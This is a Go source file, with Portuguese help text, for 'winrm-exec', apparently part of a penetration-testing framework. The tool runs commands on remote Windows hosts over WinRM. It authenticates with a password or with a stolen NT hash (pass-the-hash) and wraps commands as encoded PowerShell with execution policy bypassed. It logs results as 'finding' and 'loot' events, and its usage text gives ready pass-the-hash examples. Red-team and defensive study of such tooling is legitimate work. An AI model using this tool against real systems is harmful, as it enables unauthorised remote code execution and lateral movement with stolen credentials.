package main

import (
	"encoding/hex"
	"fmt"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"
)

const version = "1.0"

type options struct {
	host     string
	port     int
	ssl      bool
	verify   bool
	path     string
	user     string
	domain   string
	password string
	ntHash   string
	basic    bool
	command  string
	useCmd   bool
	timeout  time.Duration
	execWait time.Duration
	outFile  string
	quiet    bool
	jsonOut  bool
}

func usage() {
	fmt.Fprintf(os.Stderr, `winrm-exec %s — executa um comando num host Windows via WinRM (WS-Management)

USO
  winrm-exec -s <host> -u <usuario> (-w <senha> | -H <nthash>) -c "<comando>" [opções]
  winrm-exec -s <host> -u <usuario> -w <senha> "comando aqui"

CONEXÃO
  -s, -host <host>   host alvo (IP ou nome)
  -p, -port <n>      porta (padrão: 5985; 5986 com -ssl)
  -ssl, -tls         usa HTTPS/5986 (TLS encripta o tráfego WS-Man)
  -verify            valida o certificado TLS (padrão: aceita qualquer, p/ certo auto-assinado)
  -path <caminho>    endpoint WS-Man                               (padrão: /wsman)
  -timeout <s>       timeout por requisição HTTP                   (padrão: 30)
  -exec-timeout <s>  teto de relógio esperando a saída do comando  (padrão: 180)

AUTENTICAÇÃO
  -u, -user <user>   usuário; aceita DOMINIO\user ou user@dominio
  -d, -domain <dom>  domínio (se não vier embutido no -u)
  -w, -pass <senha>  senha
  -H, -hash <hash>   NT hash (32 hex) para PASS-THE-HASH
  -basic             usa HTTP Basic em vez de NTLM (exige AllowUnencrypted no HTTP, ou -ssl)

COMANDO
  -c <comando>       comando a executar (também aceito como argumento solto)
  -cmd               roda via cmd.exe direto (padrão: PowerShell -EncodedCommand)

SAÍDA
  -o <arquivo>       grava a saída do comando
  -json              NDJSON no stdout (begin/port/finding/loot/end), progresso no stderr
  -q                 silencia o progresso no stderr
  -h, --help         esta ajuda

NOTAS
  O NTLM autentica a CONEXÃO, então o programa reusa o mesmo socket para todo o
  ciclo do shell. Em HTTP (5985) sem message-encryption, o WinRM precisa de
  AllowUnencrypted=true; se o host recusar, use -ssl (5986), onde o TLS encripta.
  O modo PowerShell manda o comando como -EncodedCommand (base64 de UTF-16LE), o que
  evita problemas de aspas/escape; -cmd manda a linha crua para o cmd.exe.

EXEMPLOS
  # whoami com senha, via PowerShell (padrão)
  winrm-exec -s 10.0.0.5 -u 'CORP\Administrador' -w 'Senha123' -c 'whoami /all'

  # pass-the-hash sobre HTTPS
  winrm-exec -s dc01.corp.lab -ssl -u svc -d corp.lab -H <nthash> -c 'hostname'

  # cmd.exe direto, saída para o motor em NDJSON
  winrm-exec -s 10.0.0.5 -u user -w pass -cmd -c 'ipconfig /all' -json | jq -c .
`, version)
}

func die(format string, a ...any) {
	msg := fmt.Sprintf(format, a...)
	fmt.Fprintf(os.Stderr, "winrm-exec: %s\n", msg)
	fmt.Fprintln(os.Stderr, `tente "winrm-exec -h"`)
	jsonEnd(false, msg)
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{path: "/wsman", timeout: 30 * time.Second, execWait: 180 * time.Second}
	var positional []string
	next := func(i *int, name string) string {
		if *i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		*i++
		return argv[*i]
	}
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		switch a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-s", "-host":
			o.host = next(&i, a)
		case "-p", "-port":
			o.port, _ = strconv.Atoi(next(&i, a))
		case "-ssl", "-tls":
			o.ssl = true
		case "-verify":
			o.verify = true
		case "-path":
			o.path = next(&i, a)
		case "-u", "-user":
			o.user = next(&i, a)
		case "-d", "-domain":
			o.domain = next(&i, a)
		case "-w", "-pass":
			o.password = next(&i, a)
		case "-H", "-hash":
			o.ntHash = strings.TrimSpace(next(&i, a))
		case "-basic":
			o.basic = true
		case "-c", "-command":
			o.command = next(&i, a)
		case "-cmd":
			o.useCmd = true
		case "-timeout":
			v, _ := strconv.Atoi(next(&i, a))
			o.timeout = time.Duration(v) * time.Second
		case "-exec-timeout":
			v, _ := strconv.Atoi(next(&i, a))
			o.execWait = time.Duration(v) * time.Second
		case "-o":
			o.outFile = next(&i, a)
		case "-json", "--json":
			o.jsonOut = true
		case "-q":
			o.quiet = true
		default:
			if strings.HasPrefix(a, "-") && a != "-" {
				die("opção desconhecida: %s", a)
			}
			positional = append(positional, a)
		}
	}
	if o.command == "" && len(positional) > 0 {
		o.command = strings.Join(positional, " ")
	}
	if o.host == "" {
		usage()
		fmt.Fprintln(os.Stderr, "\nwinrm-exec: falta -s <host>")
		os.Exit(2)
	}
	if o.command == "" {
		usage()
		fmt.Fprintln(os.Stderr, "\nwinrm-exec: falta o comando (-c \"...\" ou como argumento)")
		os.Exit(2)
	}
	if o.user == "" {
		die("falta -u <usuario>")
	}
	if o.port == 0 {
		if o.ssl {
			o.port = 5986
		} else {
			o.port = 5985
		}
	}
	return o
}

// splitUserDomain separa DOMINIO\user ou user@dominio, respeitando -domain explícito.
func splitUserDomain(rawUser, flagDomain string) (user, domain string) {
	user, domain = rawUser, flagDomain
	if i := strings.IndexAny(rawUser, `\/`); i >= 0 {
		if domain == "" {
			domain = rawUser[:i]
		}
		user = rawUser[i+1:]
	} else if i := strings.IndexByte(rawUser, '@'); i >= 0 {
		if domain == "" {
			domain = rawUser[i+1:]
		}
		user = rawUser[:i]
	}
	return user, domain
}

func main() {
	o := parseArgs(os.Args[1:])
	jsonOut = o.jsonOut
	if jsonOut {
		jsonBegin(os.Args[1:])
		sigCh := make(chan os.Signal, 1)
		signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)
		go func() {
			<-sigCh
			jsonEnd(false, "interrompido por sinal")
			os.Exit(130)
		}()
	}

	bareUser, domain := splitUserDomain(o.user, o.domain)

	h := &httpConn{
		host:    o.host,
		port:    o.port,
		ssl:     o.ssl,
		verify:  o.verify,
		timeout: o.timeout,
		path:    o.path,
		user:    bareUser,
		domain:  domain,
	}

	var authDesc string
	switch {
	case o.basic:
		if o.password == "" {
			die("-basic exige -w <senha>")
		}
		h.mode = authBasic
		h.basicB64 = b64([]byte(o.user + ":" + o.password))
		authDesc = "HTTP Basic (" + o.user + ")"
	case o.ntHash != "":
		nt, err := hex.DecodeString(o.ntHash)
		if err != nil || len(nt) != 16 {
			die("NT hash inválido (esperado 32 hex)")
		}
		h.mode = authNTLM
		h.ntHash = nt
		authDesc = fmt.Sprintf("NTLM pass-the-hash (%s)", userAt(bareUser, domain))
	case o.password != "":
		nt := ntlmBytes(o.password)
		h.mode = authNTLM
		h.ntHash = nt[:]
		authDesc = fmt.Sprintf("NTLM (%s)", userAt(bareUser, domain))
	default:
		die("falta credencial: use -w <senha> ou -H <nthash>")
	}

	scheme := "http"
	if o.ssl {
		scheme = "https"
	}
	toURL := fmt.Sprintf("%s://%s%s", scheme, net.JoinHostPort(o.host, strconv.Itoa(o.port)), o.path)

	w := &winrmClient{h: h, toURL: toURL, opTimeout: 60, cmdTimeout: o.execWait}
	defer h.close()

	logf(o, "[*] conectando a %s — %s", toURL, authDesc)
	if err := w.openShell(); err != nil {
		die("abrir shell WinRM: %v", err)
	}
	logf(o, "[*] shell aberto (ShellId=%s)", w.shellID)

	command, args, skip := buildCommand(o)
	cmdID, err := w.runCommand(command, args, skip)
	if err != nil {
		w.deleteShell()
		die("executar comando: %v", err)
	}

	stdout, stderr, exit, rerr := w.receiveOutput(cmdID)
	if rerr != nil {
		w.signalTerminate(cmdID)
		w.deleteShell()
		die("receber saída: %v", rerr)
	}
	w.signalTerminate(cmdID)
	w.deleteShell()

	reportResult(o, w, bareUser, domain, exit, stdout, stderr)

	if exit > 0 && exit < 126 {
		os.Exit(exit) // propaga o exit code remoto quando cabe
	}
	os.Exit(0)
}

func userAt(user, domain string) string {
	if domain == "" {
		return user
	}
	return domain + `\` + user
}

func logf(o *options, format string, a ...any) {
	if o.quiet {
		return
	}
	fmt.Fprintf(os.Stderr, format+"\n", a...)
}

// buildCommand monta (executável, argumentos, skipCmdShell) conforme o modo.
func buildCommand(o *options) (string, []string, bool) {
	if o.useCmd {
		return o.command, nil, false
	}
	return "powershell.exe",
		[]string{"-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-EncodedCommand", psEncode(o.command)},
		true
}

// reportResult imprime a saída e emite port/finding/loot.
func reportResult(o *options, w *winrmClient, user, domain string, exit int, stdout, stderr []byte) {
	target := net.JoinHostPort(o.host, strconv.Itoa(o.port))
	transport := "HTTP/NTLM"
	switch {
	case o.ssl && o.basic:
		transport = "HTTPS/Basic"
	case o.ssl:
		transport = "HTTPS/NTLM"
	case o.basic:
		transport = "HTTP/Basic"
	}
	mode := "PowerShell"
	if o.useCmd {
		mode = "cmd.exe"
	}

	// saída humana no stdout (fora do modo JSON) e/ou arquivo
	out := string(stdout)
	if len(stderr) > 0 {
		if out != "" && !strings.HasSuffix(out, "\n") {
			out += "\n"
		}
		out += string(stderr)
	}
	if !jsonOut {
		if out != "" {
			fmt.Print(out)
			if !strings.HasSuffix(out, "\n") {
				fmt.Println()
			}
		}
		logf(o, "[*] exit code remoto: %d", exit)
	}
	if o.outFile != "" {
		if err := os.WriteFile(o.outFile, []byte(out), 0o600); err != nil {
			fmt.Fprintf(os.Stderr, "[!] -o: %v\n", err)
		} else {
			logf(o, "[*] saída gravada em %s", o.outFile)
		}
	}

	emit("port", ev{"host": o.host, "port": o.port, "proto": "tcp", "state": "open", "service": "wsman"})

	detail := fmt.Sprintf("Execução remota autenticada via WinRM (%s) em %s como %s. "+
		"Comando (%s): %s — exit code %d. Credencial válida confirma foothold com execução de código no host.",
		transport, target, userAt(user, domain), mode, o.command, exit)
	emit("finding", ev{
		"ftype": "winrm-exec", "sev": "high",
		"title":  "Execução remota via WinRM em " + userAt(user, domain) + "@" + o.host,
		"detail": detail,
		"host":   o.host, "port": o.port, "alvo": target,
		"user": userAt(user, domain), "exit": exit,
		"cmds": []string{fmt.Sprintf("winrm-exec -s %s -u %s -c '%s'", o.host, o.user, o.command)},
	})
	if preview := strings.TrimSpace(out); preview != "" {
		if len(preview) > 4000 {
			preview = preview[:4000] + "…"
		}
		emit("loot", ev{"key": "winrm-stdout", "preview": preview, "bytes": len(out)})
	}
	logf(o, "[+] comando executado em %s", target)
}
